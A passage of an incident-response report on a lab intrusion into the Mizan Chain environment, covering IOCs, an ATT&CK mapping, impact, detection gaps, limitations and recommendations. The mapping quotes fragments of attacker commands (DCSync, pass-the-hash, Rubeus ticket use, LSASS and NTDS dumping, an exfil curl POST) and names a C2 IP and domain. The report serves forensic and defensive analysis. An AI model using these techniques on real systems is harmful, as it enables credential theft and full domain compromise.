| `Rubeus.exe` (474,112 B) | `aaeb69f93cfbbcb481b50157531d1f8a38fb13723262d49fe3a945361ba5a8b1` | F4.3, F5; DF-21 |
| `Certify.exe` (995,840 B) | `19f8744d31864991d5312abbc53a1706fd13e0a227fc42bccf6060b35bd8f5ec` | F4.3, F5; DF-21 |
| `EfsPotato` (`ep.exe`/`ep.jpg`) | (see `web01_toolkit_inventory.txt`) | DF-21, C-05 |
| `ps.exe`, `gp.exe`, `sp.exe`, `jp.exe` | (see F15/F23) | F13, F23 |
| `job.ps1` (RunCommand loader) | `6158c9e50d84cdd4…` | DF-41 |
| `adm.kirbi` (Kerberos TGT ticket) | `7a2c9b3b3f6429f2…` | DF-41 |
| Poisoned registry layers (`settle.py` clean `9d58a28b…` → `HIJACK-MARKER` v1 `46d26dd0…` / v2 `ba890ce3…`) | (see `k8s01_registry_poisoning_notes.txt`) | DF-32/DF-33, C-12 |
| web shells `x/y/r/g/s/e/sh/put/srv/srv2/f.ASHX` | (see `evidence/azure_uploads.txt`) | F1, F23 |

### 7.8 Credential-exposure register (facts only — values withheld)

| Credential | Where exposed | Containment action implied |
|---|---|---|
| Domain account passwords (`svc_settle`, `adm.r.cruz`, `svc_deploy`) | k8s secrets, LDAP dump, cleartext command lines | rotate all; revoke issued certs |
| `helpdesk.temp` password | AD `Description` (cleartext) + Entra | rotate; remove GA; delete/disable |
| `krbtgt` hash | DCSync (F4.2) | **double** `krbtgt` reset |
| SAM/SECURITY/SYSTEM + NTDS.dit | dc01 dump → exfil | treat all domain creds as compromised |
| `MizanPay-Deploy` client secret | Key Vault `mizanpay-deploy-client`; `findstr` on web01 | rotate; remove VM Contributor |
| `mizanpay-backups-sas` | Key Vault secret; used to pull blobs | rotate SAS/key |
| `mizanpay-db` / `app-mizanpay-db` connection string | Key Vault | rotate DB creds |
| `pentest-i200-test` app credential | attacker-created | **delete** app+SP |
| `SIM-Vendor` app credential | attacker-added | remove credential; delete app if unused |
| payments secrets (`settlement-bank` etc.) + `deployer` SA token | k8s + poisoned image | rotate; rebuild image; rebuild cluster trust |

---

## 8. MITRE ATT&CK Mapping

Mapped **only** from observed evidence; each row cites the supporting artefact. Rows marked **[MDE]**
are corroborated by Defender for Endpoint detection names; rows citing `runcommand_*` come from the
recovered RunCommand script bodies (F12).

### 8.1 Initial Access / Execution

| Technique | ID | Evidence |
|---|---|---|
| Exploit Public-Facing Application | T1190 | SQLi `/Track.aspx?ref=`; PostgreSQL `COPY … FROM PROGRAM`; KYC upload `.jpg`/`.ASHX` bypass (F1, F3, F23) |
| Valid Accounts | T1078 / T1078.004 | `svc_settle`, `adm.r.cruz`, `helpdesk.temp`, `svc_deploy`; `MizanPay-Deploy` SP (F4, F7, F25) |
| Command and Scripting Interpreter: PowerShell | T1059.001 | RunCommand `scriptNN.ps1` as SYSTEM (F5, F12) |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | `sh /tmp/pl.sh`, `bash -c` on lnx01 (F3) |
| Command and Scripting Interpreter: Windows Command Shell | T1059.003 | web-shell `cmd /c`, `pth.bat` (F2) |
| Cloud Administration Command | T1651 | **Azure VM Run Command** — 1,646 actions; 690 recovered bodies **[MDE: *Azure RunScript used to deploy malicious code*]** (F5, F12, F24) |
| Container Administration Command | T1609 | Kubelet `/run/…?cmd=` exec into pods (F3) |
| Scheduled Task/Job | T1053.005 | ws01 `\IT\*` tasks — **resolved benign (`r.cruz`)** (F6) |

### 8.2 Persistence / Privilege Escalation

| Technique | ID | Evidence |
|---|---|---|
| Account Manipulation: Additional Cloud Roles | T1098.003 | `Helpdesk Temp` + `Renzon Cruz (admin)` → Global Administrator outside PIM (F7, F25) |
| Account Manipulation: Additional Cloud Credentials | T1098.001 | Credential `pentest-i251` added to `SIM-Vendor`; Key Vault secret reads (F25, F26) |
| Create Account: Cloud Account | T1136.003 | `pentest-i200-test` app+SP created by `helpdesk.temp` (F7, F25) |
| Steal or Forge Authentication Certificates | T1649 | AD CS **ESC1** (`MizanVPNUser`) → PKINIT TGT (F4, F18, F20) |
| Valid Accounts: Domain Accounts | T1078.002 | `adm.r.cruz` PKINIT/pass-the-ticket, DCSync as SYSTEM (F4) |
| Exploitation for Privilege Escalation | T1068 | PostgreSQL `COPY FROM PROGRAM` → `postgres`; **GodPotato/JuicyPotato/EfsPotato/SpoofPrnt on web01 [MDE]** (F3, F13) |
| Deploy Container | T1610 | Pod `pentest-hijack-check` created in `payments` (F22) |
| Implant Internal Image | T1525 | poisoned production image `settlement-engine:1.4.0` (F22) |
| Supply Chain Compromise: Software Supply Chain | T1195.002 | same as T1525 (F22) |

### 8.3 Defense Evasion

| Technique | ID | Evidence |
|---|---|---|
| Impair Defenses: Disable or Modify Tools | T1562.001 | `Add-MpPreference -ExclusionPath/-Process`; **[MDE: *Defender detection bypass*]**; ASR in AUDIT (F12, F13, F17) |
| Masquerading | T1036 | `mk.exe`→`mk2.exe`→`mkx.exe`; IT-task names (F12) |
| Indicator Removal | T1070 | probe pod repeatedly created/deleted; RunCommand extension state deleted (F22, F24) |
| Modify Authentication Process | T1556 | AD CS template abuse + PKINIT (F4); AAD Connect Provisioning Agent control + new Entra app credential (DF-53, C-33) |
| Obfuscated Files or Information | T1027 | base64 `pth.bat`; `mk2/mkx` and C# `MiniDumpWriteDump` recompiles (F12) |

### 8.4 Credential Access

| Technique | ID | Evidence |
|---|---|---|
| OS Credential Dumping: LSASS Memory | T1003.001 | `comsvcs.dll MiniDump` on dc01/web01/ws02 (F2, F5) |
| OS Credential Dumping: SAM / LSA Secrets / NTDS | T1003.002/.004/.003 | `reg save`; `ntdsutil ifm create full`; `esentutl /vss` (F5, F15) |
| OS Credential Dumping: DCSync | T1003.006 | 4662 replication (`svc_settle`/`WEB01$`/`dc01$`); `lsadump::dcsync /user:krbtgt`; remote attempts **failed** but **local SYSTEM DCSync on dc01 succeeded** (F4, F20; DF-48, C-28, D-09) |
| OS Credential Dumping: Cached Domain Credentials | T1003.005 | `lsadump::cache` on ws02 (F5) |
| Unsecured Credentials: Credentials In Files | T1552.001 | `findstr "MizanPay-Deploy"`; kubeconfig `cat`; **`helpdesk.temp` pwd in AD `Description`** (F3, F5, F11) |
| Unsecured Credentials: Container API | T1552.007 | kubelet `/run`; SA token `cat` (F3) |
| Unsecured Credentials: Private Keys | T1552.004 | `settlement-ad` key read via `cat /keys/*`; PFX `ad4.pfx` (F3, F4) |
| Steal Application Access Token | T1528 | `deployer-token`; SP secret; IMDS token (F3, F5) |
| Kerberoasting / AS-REP Roasting | T1558.003/.004 | `Rubeus kerberoast/asreproast` (F4) |
| Credentials from Web Browsers | T1555.003 | Edge `Login Data`/`Cookies`/`Web Data` from ws02/ws03/ws05–07 **[MDE: browser theft]** (F14) |
| Credentials from Password Stores | T1555.004 | `Microsoft\Credentials`, `Vault`, DPAPI master keys (F14) |
| Steal Web Session Cookie | T1539 | Edge `Cookies` exfiltrated (F14) |

### 8.5 Discovery

| Technique | ID | Evidence |
|---|---|---|
| Account Discovery: Domain Account | T1087.002/.004 | `/tmp/ld.py`; Defender `IdentityQueryEvents`; Graph `/users/delta()` (F3, F25, F27) |
| Permission Groups Discovery: Domain Groups | T1069.002 | `ld.py` group queries (F3) |
| File and Directory Discovery | T1083 | `find /opt/mizan-deploy`, `findstr`, `ls -la /keys` (F3) |
| Remote System Discovery | T1018 | `getent hosts`, `nc -z` to dc01/k8s nodes (F3) |
| Active Scanning | T1595 | 84,668 `/admin/Default.aspx` requests; kubelet `10250` port-scan (F1, F3) |
| Container and Resource Discovery | T1613 | `kubectl get ns/pods/nodes -o wide`, `auth can-i --list` (F3) |
| Cloud Service Discovery | T1526 | 4,377 `GET /servicePrincipals`; `estimateAccess` (F25) |
| System Owner/User Discovery | T1033 | `whoami`, `whoami /groups` (F2) |

### 8.6 Lateral Movement / Collection / C2 / Exfiltration

| Technique | ID | Evidence |
|---|---|---|
| Remote Services: SMB/Windows Admin Shares | T1021.002 | `net use \\web01\C$`, `net use R: \\10.10.1.10\artx`, `sc \\dc01 query` (F2, F6) |
| Use Alternate Authentication Material: Pass the Hash | T1550.002 | `sekurlsa::pth /user:adm.r.cruz /ntlm:…` (F5) |
| Use Alternate Authentication Material: Pass the Ticket | T1550.003 | `Rubeus ptt /ticket:adm.kirbi` on ca01 (F4, F20) |
| Remote Services (LDAP/WinRM/WMI) | T1021 | `ld.py` binds to dc01:636; WinRM/WMI; `Invoke-Command` (F3, F15) |
| Remote Services: Windows Remote Management | T1021.006 | dc01 Amcache `wsmprovhost.exe` 12-07T00:00:19 (F15) |
| Remote Services: RDP | T1021.001 | interactive side-session ws01→fs01 as `adm.r.cruz` (DF-56, MF-22, C-35) |
| Data from Local System | T1005 | NTDS.dit/IFM, SAM/SECURITY/SYSTEM, `lsass.dmp` (F5, F8) |
| Data from Information Repositories | T1213 / T1213.002 | k8s payment secrets; LDAP dump; SharePoint/M365 enumeration + CEO mailbox hunt (F3, F12, F26) |
| Automated Collection | T1119 | `base64 -w0 sec/*.txt` loop over all secrets on lnx01 (F3) |
| Data Staged: Local Data Staging | T1074.001 | `sec/*.b64`, `C:\Temp\artx`, `C:\Temp\loot\ws02`, `C:\CorpData`, `C:\Temp\artex_stage` (F3, F16) |
| Archive Collected Data | T1560 | `Compress-Archive` of `kyc`/`exports` + `C:\CorpData\*` into `C:\Temp\artex_stage` (F8, F12) |
| Application Layer Protocol: Web Protocols | T1071.001 | HTTPS to `artex.agenticir.si`; **`curl POST …/api/workspace/upload?path=…/exfil` (`script3`)** (F8, F12) |
| Ingress Tool Transfer | T1105 | `curl -o C:\artx\pp.jpg`; tool downloads from `…/CUS-777777/` (F1, F12) |
| Non-Application Layer Protocol | T1095 | kubelet API `10250` exec channel (F3) |
| Web Service | T1102 | web shell (`f/put/sh.ASHX`) as the C2/command channel (F1) |
| Exfiltration Over C2 Channel | T1041 | ~179 MiB served at edge; NTDS.dit 100 MB via `f.ASHX` (F8) |
| Exfiltration Over Web Service | T1567 / T1567.002 | staged k8s secrets; browser/DPAPI loot via `put.ASHX`; SAS `GetBlob` of six backups (F8, F14, F26) |
| Data from Cloud Storage Object | T1530 | six backup blobs from `stmizanbackups` via SAS (F26) |
| Data Manipulation: Stored Data Manipulation | T1565.001 | SQLi `DELETE FROM artex_out` (F1) |
| Email Collection (absence) | T1114 | **no mailbox forwarding / inbox rule** (F26) |
| Account Access Removal | — | *Not observed* (no 4720/4728/4732/4756; no 1102) |

---

## 9. Impact Assessment

### 9.1 Confirmed scope of compromise
- **Hosts acted on:** web01, dc01, ca01, fs01, lnx01, k8s01, k8s02, ws01–ws07, egress01 (all 15 lab
  machines appear in the data; every Windows VM received attacker-issued SYSTEM RunCommands). **fs01 was
  driven by a second, independent SYSTEM RunCommand playbook** (DF-51, C-31), and **dc01's domain secrets
  were obtained in place** — a **local SYSTEM DCSync succeeded** for `krbtgt` + `adm.r.cruz` (DF-48, C-28).
- **Azure control plane:** subscription `8dd530e7-…` — the `MizanPay-Deploy` SP (VM Contributor) abused
  for 1,646 fleet-wide RunCommands (F5, F12, F24).
- **Entra ID tenant** `074e3f93-…`: two permanent **Global Administrator** grants outside PIM; a
  credential-bearing backdoor app (`pentest-i200-test`); a backdoored vendor connector app
  (`SIM-Vendor`); one locked-out user (`e.costa`) (F7, F25).
- **Kubernetes payments platform:** all 9 payment secrets read; a **poisoned production image**
  (F3, F22).
- **Cloud data:** Key Vault secrets read; **six backup blobs** pulled via SAS (F26).

### 9.2 Data exposed
NTDS.dit (**100,663,296 B transferred; 100,663,523 B IIS response framing**), `krbtgt` and all domain
hashes (obtained by `ntds.dit` theft **and** by a local SYSTEM DCSync on dc01), SAM/SECURITY/SYSTEM
hives, `lsass.dmp`, **9 Kubernetes payment secrets** (`settlement-ad`, `mizanpay-db`,
`mizanpay-api-keys`, `payout-partners`, `payment-providers`, `merchant-acquiring`, `fx-rates-provider`,
`settlement-bank`, `deployer-token`), `kube-system/k8s01|k8s02.node-password.k3s`, the LDAP directory
dump, corporate finance/HR/IT/Treasury data — harvested into **`loot.zip` (2,462,555 B)** — and
fleet-wide browser/DPAPI credential stores.

### 9.3 Severity rationale
The investigation did not assign an organisation-wide severity (the source material defines none).
However, the impact characteristics are unambiguous: **complete Active Directory compromise (Golden-Ticket
capability), tenant-wide Global Administrator compromise with persistence, theft of the payment signing
and bank-SFTP key material, and a durable code-execution foothold in a production payments image.**
Where a severity is implied by the evidence, it is stated at the finding level; no severity is invented
for the report as a whole.

### 9.4 Business impact
- **Payments integrity:** theft of `settlement-bank` (`bank_sftp_ed25519`, `payment_signing.pem`) and the
  settlement image implies potential forgery/redirection risk for settlement batches.
- **Identity/trust:** `krbtgt` DCSync and permanent GA grants mean the entire directory and tenant must be
  treated as compromised; `adm.r.cruz`'s MFA exclusion compounds this.
- **Third-party/SSO:** fleet-wide browser/DPAPI theft exposes reusable sessions for every user.
- **Recovery cost:** `dc01`/`ca01` rebuild, **double `krbtgt` reset (now mandatory — local DCSync
  succeeded)**, full credential rotation, Entra app cleanup (including the credential added via the
  controlled AAD Connect Provisioning Agent), RDP-session review, and image/cluster trust rebuild.

---

## 10. Detection and Control Assessment

### 10.1 What worked
- **Lab ELK rules (965 alerts / 16 rules):** correctly covered AD CS ESC1 (ESC1-template-request 13,
  ESC1-san-mismatch 12, ESC1-chain 3, template-change 2), PKINIT (46), egress/C2
  (egress-destination 504, k8s-egress 151, egress01-tamper 104, own-public-IP 40), cloud sign-in
  anomalies (reserved-signins 13, linux-cloud-auth 29) and k8s secret access. `[EVID-090][EVID-091]`
- **Microsoft Defender for Endpoint:** **239 unique window detections** independently named every stage
  the SIEM rules missed — the web shell, the PostgreSQL database-service shell, the RunCommand delivery,
  the AD CS/mimikatz/NTDS tooling, the browser/DPAPI theft, and the potato privilege-escalation tools.
  `[EVID-130][EVID-132]`
- **Shipped network IDS (Suricata):** the packaged Suricata set independently detected the intrusion on
  the wire — curl-to-raw-IP (×39), `.tgz` tool download (×7) and WinRM (×6) — from 19:11Z (NF-11).

### 10.2 Coverage gaps (SIEM engineering)
| Gap | Impact | Independent coverage |
|---|---|---|
| No dedicated upload/web-shell rule | Initial access (F1) visible only via AppGW/IIS/manual correlation | **MDE:** *Possible web shell file and post-exploitation activity* |
| No Azure Run Command rule | 1,646 SYSTEM-level executions (F5/F12) invisible to alerting | **MDE:** *Azure RunScript used to deploy malicious code* |
| No PostgreSQL `COPY FROM PROGRAM` rule | The lnx01 foothold (F3) unflagged | **MDE:** *Suspicious shell execution from database service* |
| No kubelet `10250 /run` rule | Container admin-command abuse (T1609) unflagged | **MDE** flagged the lnx01 loader/exec chain |
| No kubeconfig / SA-token rule | Credential/token theft unflagged | — |
| ws01 `\IT\*` tasks unflagged | Resolved benign (F6) — no rule needed | — |
| No egress allow-list review / exception alerting | The lab proxy **allow-listed the C2 whole-IP** `37.27.52.19` (DF-37) | Suricata flagged the flows (NF-11) |
| No kubelet `/logs/` path-traversal rule | A second cluster-admin credential path (`k3s.yaml`) (DF-14) | — |

### 10.3 The critical control failure: detection without prevention
Across the full MDE window, `detectionStatus ∈ {Detected, None}` and `action = null` for every row — **no
`Blocked`/`Quarantined`/`Remediated` status was recorded**. On dc01, Defender signature-classified
`mk.exe` as `HackTool:Win32/Mimikatz!pz`, yet ASR ran in **Audit** (`Action: AUDIT`) and `MPDetection`
showed `Threat:0,0,0`. The WAF was likewise in **Detection** mode (112,185 matched signatures, only
3,012 "Detected", zero prevented). The actor therefore achieved **every** objective despite pervasive
detection. `[EVID-131][EVID-170][EVID-016]`

### 10.4 Posture gaps observed
- World-readable deployment kubeconfig (`/opt/mizan-deploy/kubeconfig`) on the DB host.
- Kubelet API `10250` reachable from the DB host with `/run` exec.
- `MizanVPNUser` AD CS template ESC1 (enrollee-supplied subject, Domain Users can enroll).
- `MizanPay-Deploy` SP holding standing Virtual Machine Contributor on `rg-prod-compute`.
- `adm.r.cruz` Conditional Access MFA exclusion.
- `helpdesk.temp` password stored in cleartext in the AD `Description` attribute and synced to Entra.
- The egress proxy **allow-listed the C2 IP** `37.27.52.19` as a whole (DF-37) — an allow-list that
  should be exception-reviewed and minimised.
- Kubelet `/logs/` served arbitrary files (path traversal) to a cluster-admin credential (`k3s.yaml`) (DF-14).
- AD CS template issuance for `MizanVPNUser` required **no manager approval** (DF-44, C-26).

---

## 11. Objectives — Validation

Each of the ten objectives was validated against the evidence. All
ten are supported; one sub-claim (the `cloudadmin` ROPC) is contradicted.

| # | Objective | Status | Key evidence | Notes |
|---|---|---|---|---|
| 1 | Establishing the evidence and timeline | **Supported** | 47 ELK streams (24.1 M docs); 20 triage collections; `Azure Logs/` (~25 GB); 22/22 network captures; 11 Windows + 4 Linux memory images; 8 disk images | Master timeline §6 + §6.1; corroborated across ≥2 of six planes |
| 2 | Initial access: WAF → IIS → API → database | **Supported** | WAF 112,185 hits; SQLi `UPDATE admin_users`; `COPY FROM PROGRAM`; upload bypass (F1, F23) | Edge + app + DB layers all evidenced |
| 3 | Kubernetes compromise and first domain credential | **Supported** | kubelet 10250 `/run`; kubeconfig read; `settlement-ad` → `svc_settle` (F3) | First domain cred dated 19:18–19:20 |
| 4 | AD compromise, refused DCSync, and certificate escalation | **Supported** | 4662 Get-Changes (refused/partial) → full DCSync; ESC1 → PKINIT (F4, F20) | "Refused" confirmed by access-mask difference |
| 5 | Azure Run Command and domain hash acquisition | **Supported** | 1,646 RunCommands; SAM/SECURITY/SYSTEM + NTDS + lsass on dc01 (F5, F12, F24) | Two control-plane sources agree |
| 6 | ws01 credential theft and lateral movement | **Supported** | ws01 staging; ws02/dc01/web01 theft; ws04 lateral to `artx`; `\IT\*` benign (F6, F14) | ws01 not the theft host — theft concentrated elsewhere |
| 7 | Entra ID Global Administrator escalation | **Supported** | Two permanent GA grants outside PIM; backdoor apps (F7, F25) | Performed by `adm.r.cruz` |
| 8 | Sensitive data access and exfiltration | **Supported** | NTDS.dit 100,663,296 B (transferred; IIS framing 100,663,523 B); ~179 MiB served; six backup blobs (F8, F16, F26) | Edge-reconciled volume |
| 9 | Detection coverage and incident timeline | **Supported** | 965 alerts/16 rules; 239 MDE detections; zero blocks (F9, F13) | Gap = SIEM + response, not visibility |
| 10 | Final IR briefing and evidence gaps | **Supported** | §12 gaps; §13 recommendations; ROPC correction | Evidence-absence framed as absence-in-scope |

**Contradiction of record (Objectives 6/7 boundary):** the fs01 Sysmon `cloudadmin` ROPC command line is
directly observed, but the Entra sign-in logs show **every** `cloudadmin` password-grant attempt returning
`50126` — the credential theft is **CONTRADICTED**, and the Entra escalation used `adm.r.cruz` (F21, F25).
This is preserved rather than silently resolved.

---

## 12. Limitations and Evidence Gaps

### 12.1 Resolved during the investigation
1. **`helpdesk.temp` origin — RESOLVED.** Environment-provisioning, not attacker-created: the RunCommand
   `Script_mzc-ad-populate_0.ps1` ran `New-ADUser`/`Set-ADUser` on dc01 at **2026-12-04T23:49:09Z** and
   wrote the password **in cleartext** into the AD `Description` attribute; Entra provisioning synced it
   at 2026-12-06T17:28:58Z. The actor's LDAP dump read it. **Assessment: credential found in cleartext in
   the directory — not brute-forced.** `[EVID-100]`
2. **fs01/ws03–ws07 "acted-on" outcome — RESOLVED.** Decoded RunCommand bodies show LDAP recon, ESC1 and
   browser/DPAPI credential theft ran on the workstations — acted-on **and** credential-harvested (F12,
   F14).
3. **ws01 `\IT\*` tasks — RESOLVED as benign** (`r.cruz` automation, F6).
4. **Exfil byte counts — RECONCILED.** AppGW and IIS agree at ~179 MiB out / 27–37 MiB in (F8).
5. **Defender blocked-vs-successful — RESOLVED (partly).** No `Blocked`/`Quarantined` events exist in the
   MDE window; a few mimikatz runs returned "Access is denied" in their own stdout (a runtime failure,
   not a recorded block) (F13).
6. **Detection coverage — REASSESSED.** MDE detected every stage the 16 rules missed; the gap was SIEM
   engineering + response, not endpoint visibility (F9, F13).

### 12.2 Residual / by-design limitations (evidence-absence within scope)
1. **Additional repositories — now analysed (v1.1).** `Network Logs & PCAPs/`, `Memory Dumps/` and
   `Forensics Image/` were analysed in the additional phase (§3.4–§3.6, §4.10). Residual limitations
   within that analysed scope are listed in items 12–17 below.
2. **dc01 `.evtx` collection gap.** dc01's KAPE collection contains zero `.evtx`; compensated by
   agent-forwarded telemetry (`logs-system.security`, `logs-windows.sysmon_operational`) (F18).
3. **No DNS/AD-audit coverage during the core window.** `logs-mizan_dc.dns_audit` ends 18:49Z;
   DNS-tunnel detection is not possible from this dataset.
4. **`logs-mizanpay.app`** has no incident-window data (ends 2026-11-30); `logs-azure.provisioning` has
   0 window records (only the 12-05 pre-stage).
5. **Sentinel/Defender alert output absent.** `SecurityAlert`/`SecurityIncident` (Sentinel) and
   `AlertInfo`/`AlertEvidence` (Defender XDR) are **not in the release**; cloud alerting was reconstructed
   from ELK's 965 alerts and MDE detections. Recorded as a gap, not a null result.
6. **No raw VNet flow-logs.** Only `NTA*` Traffic Analytics were collected.
7. **TTP-level uncertainty.** The precise on-host success of each `lsadump`/`esentutl` variant (the dumped
   `.txt`/`.dmp` files are not parsed here) and whether every staged archive actually egressed (the edge
   shows ~179 MiB, dominated by `f.ASHX`).
8. **No external reference report.** No independent account of the incident was available for line-by-line
   comparison; validation was against the ten objectives in §2.2 and the `Azure Logs/README.md` claims.
9. **Kubeconfig hardening is out of scope** (why a world-readable deployment kubeconfig sits on the DB
   host) — a control gap, not an evidentiary one.
10. **Velociraptor** traffic (03:17–03:23) is post-window IR collection, not attacker activity.
11. **Unresolved entity.** `mzcadmin` (a provisioned CA/k8s admin account) appears in provisioning and in
    a k8s02 failed logon; its role in the intrusion is **UNCONFIRMED** (not asserted as attacker use).
12. **Windows memory images are ~3 MiB short** (padded read-only view; the top page is unreliable);
    `netscan` returns no rows on dc01/fs01; `hashdump`/`lsadump`/`yarascan` are unavailable (Crypto/YARA
    absent), so **no credential-value recovery from Windows memory is claimed**. web01 and ca01 are
    **strings-only**.
13. **Linux full-RAM capture was blocked** by kernel `lockdown=integrity`; only per-process address spaces
    were recovered.
14. **ws01–ws07 disk images were not staged** (~136 GiB each). Their activity is evidenced from memory, the
    wire and the web01 exfil drop; there is **no `$MFT` timeline and no unallocated-space carving** anywhere.
15. **Network capture gaps.** Capture began 18:48Z (the first portal request, 18:46:01Z, is pre-capture) and
    stopped 23:48Z on 13 hosts (lnx01 00:41Z, k8s02 01:34Z); rollover breaks exist (egress01 20:22:10→
    20:27:42 and 21:13:07→21:17:05; lnx01 20:28:36→20:34:08; k8s02 20:31:15→20:34:11). App-Gateway egress
    obscures true external destinations. The shipped Zeek/Suricata output was used, not re-run.
16. **Attribution caveat — the `/admin/Default.aspx` HTTP-200 burst.** The App-Gateway vantage records
    84,668 requests; the IIS host-side vantage records 21,167 HTTP-200s. The burst is **contested** between
    an attacker scan and a gateway health-probe / lab load generator (§4.10, DF-25/DF-26).
17. **Handling note — credential-value hygiene.** No credential or secret **values** appear in this report
    body. Credential/secret values do remain in internal working artefacts that are **not part of this
    delivery**: the **prior** outputs (`findings.md`, `timeline.md`, `Qs_answers.md`, `evidence/*`,
    `derived/*`) and the **additional-phase** derived extracts (`network_forensics/supporting/`,
    `memory_forensics/supporting/`, `disk_forensics/supporting/`). Those trees are **withheld from the
    client package** and are flagged for a separate, verification-driven redaction pass; the prior files
    were intentionally left unmodified (do-not-touch scope). Only this report and the `reporting/` index
    are distributed.

### 12.3 Contradictions (preserved)
- **`cloudadmin` ROPC credential theft — CONTRADICTED.** The command line is directly observed (fs01,
  23:57:58) but the credential was invalid (`50126` throughout). Reported in §4.5 and §11. The new phase
  surfaced **no** independent `cloudadmin` credential material and does not adjudicate (C-24/D-01).
- **DCSync "failed" vs "succeeded" — REFINED, not contradicted.** Remote DCSync from web01/ca01 **failed**
  (RPC 1825), while a **local SYSTEM DCSync on dc01 succeeded** (D-09, C-28) — host-scoped, both correct.

---

## 13. Recommendations

Prioritised; each maps to the finding that motivates it.

1. **Rotate and reset all exposed secrets (F4, F8, F26).** Double-reset `krbtgt`; rotate all domain/admin
   credentials (`svc_settle`, `adm.r.cruz`, `svc_deploy`, `helpdesk.temp`); rotate the `MizanPay-Deploy`
   SP secret, all 9 Kubernetes payment secrets and `kube-system` node passwords. Rebuild `dc01` and `ca01`
   from trusted media given DCSync + NTDS theft.
2. **Revoke and repair Entra (F7, F25).** Remove `Helpdesk Temp` and `Renzon Cruz (admin)` from Global
   Administrator (both were added **outside PIM**); **delete the attacker-created app+SP
   `pentest-i200-test`**; **remove the attacker-added credential from `SIM-Vendor Cloud Backup Connector`**
   (or delete the app if unused); review every PIM-eligible role and the `adm.r.cruz` MFA exclusion;
   unlock/reset `e.costa` and the other sprayed users.
3. **Fix the initial-access bug (F1, F23).** Enforce server-side upload validation (content-type + magic
   bytes, not extension/case); switch the App Gateway **WAF from Detection to Prevention**; remove/patch
   the SQLi in `/Track.aspx` and `/admin/Default.aspx`.
4. **Harden Kubernetes (F3, F22).** Close kubelet `10250` anonymous auth and remove `/run` exposure;
   restrict the `deployer` SA RBAC; move the deployment kubeconfig off the DB host with least privilege;
   **rebuild/re-tag the poisoned `settlement-engine:1.4.0` image from source** and rotate the
   `settlement-bank` keys and the `deployer` SA token.
5. **Fix AD CS (F4, F18).** Remove ESC1 on `MizanVPNUser` (require manager approval / restrict SAN /
   remove enrollee-supplied subject); audit all certificate templates; revoke the four issued certificates.
6. **Reduce cloud blast radius (F24, F26).** Restrict Virtual Machine Contributor via PIM + resource
   scoping and alert on `RUNCOMMAND/ACTION`; **rotate the Key Vault secrets the actor read**
   (`mizanpay-deploy-client`, `mizanpay-backups-sas`, `app-mizanpay-db`) and invalidate the storage SAS.
7. **Detection engineering + response enablement (F9, F13).** Add SIEM rules for upload/web-shell,
   PostgreSQL `COPY FROM PROGRAM`, kubelet `/run`, kubeconfig/SA-token reads, Azure Run Command, and cloud
   IAM anomalies (app credential add, GA outside PIM, Graph mass-enumeration, password spray/lockout).
   **Defender for Endpoint already detects every one of these stages** — the priority is enabling
   **prevention/automated response** and piping MDE detections into the SIEM so they are not siloed
   (currently `action=null`, zero blocks).
8. **Segmentation (F3).** Prevent DB hosts from reaching the kubelet API and from reading deployment
   secrets; separate the payments cluster control plane.
9. **Credential hygiene (F11#1).** Prohibit storing passwords in AD `Description`/`info` attributes; alert
   on directory attributes containing secret-like strings.
10. **Email/identity hardening (F26).** Keep the (already-absent) mail-forwarding controls enforced;
    continue to monitor for mailbox rules given the `SIM-Vendor` connector's mailbox scope.
11. **Reset `krbtgt` (now mandatory) and rebuild the DC trust (F4, D-09, C-28).** The local SYSTEM DCSync
    on dc01 obtained `krbtgt` + `adm.r.cruz`, so a **double `krbtgt` reset** and `dc01`/`ca01` rebuild are
    required regardless of the failed remote attempts.
12. **Review the egress allow-list (C-17, DF-37).** The C2 IP was allow-listed as a whole; minimise the
    exception list, alert on additions, and do not permit whole-IP exceptions to attacker infrastructure.
13. **Harden hybrid identity (C-33, D-10).** Restrict who can control the AAD Connect Provisioning Agent
    gMSA; alert on Provisioning-Agent service restarts and on new app credentials added through it; review
    all app credentials with long (>1 yr) lifetimes.
14. **Add AD CS issuance controls (C-26, DF-44).** Require manager approval / restrict SANs on
    `MizanVPNUser`; alert on template issuance and PKINIT for privileged subjects.
15. **Network/host detection engineering from the new phase (NF-11, D-01…D-10).** Promote the shipped
    Suricata hunting alerts to paging; add rules for raw-IP tool downloads, large web-shell responses,
    non-DC SMB reads of `ntds.dit`, kubelet `:10250`/`/logs` access from non-control-plane hosts, and
    portal login bursts. Preserve the anti-misattribution baseline so lab/IR artefacts do not page.
16. **RDP session controls (C-35, DF-56).** Alert on interactive RDP into servers by privileged accounts
    outside change windows.

---

## 14. Conclusion

The ARTEX operator achieved **complete compromise of the Mizan Chain environment** — Active Directory,
the Kubernetes payments platform, and the Microsoft Entra tenant — in roughly five hours, and completed
**every** objective. The intrusion was low in complexity (a public-facing SQL injection, an upload-filter
bypass, an exposed kubelet API, a world-readable kubeconfig, an AD CS ESC1 template, and a standing
Virtual-Machine-Contributor service principal), but the resulting impact was maximal: domain database and
hash theft, payment signing/bank-key theft, tenant Global Administrator control with persistent
backdoors, and a durable code-execution foothold in a production container image.

The defining control failure was **detection without prevention**: the operator was detected at almost
every stage (239 Defender for Endpoint detections; a WAF firing 112,185 signatures), yet **nothing was
blocked** — ASR was in Audit, the WAF was in Detection mode, and every MDE detection carried
`action=null`. The SIEM's 16 rules covered the identity/AD CS/egress phases but missed initial access,
the database RCE and the Azure Run Command abuse.

**The chain is corroborated at every stage across at least two of the six independent evidence planes
(forwarded telemetry, on-disk triage, cloud logs, network PCAPs, memory images and full-disk images);
29 of the 35 correlation checks are fully corroborated.** The additional phase proved the CA-side ESC1
issuance, a **local SYSTEM DCSync on dc01** (so `krbtgt` reset is mandatory), a **second cloud-control
pivot on fs01**, an interactive RDP side-session, hybrid-identity abuse, and the end-to-end `loot.zip`
upload. The single material contradiction — the `cloudadmin` ROPC credential, observed in command lines
but proven invalid by Entra sign-in logs — is preserved and reported. Containment must focus on **cloud
identities and the Run Command channel**, not host artefacts alone, because the actor deliberately left
**no durable on-host persistence** and re-entered through the Azure management plane.

---

## 15. Appendices

### Appendix A — Evidence Reference Index

Every report-local reference `[EVID-nnn]` resolves here to the original artefact (repository → stream /
file → line / `_id` where captured). Derived extracts live in `investigation/evidence/` and carry their
own provenance (`_evidence_file`, `_line`, `_id`, `_index`). Ranges follow the source findings F1–F28.

| EVID | Description | Repository | Stream / file | Line / `_id` |
|---|---|---|---|---|
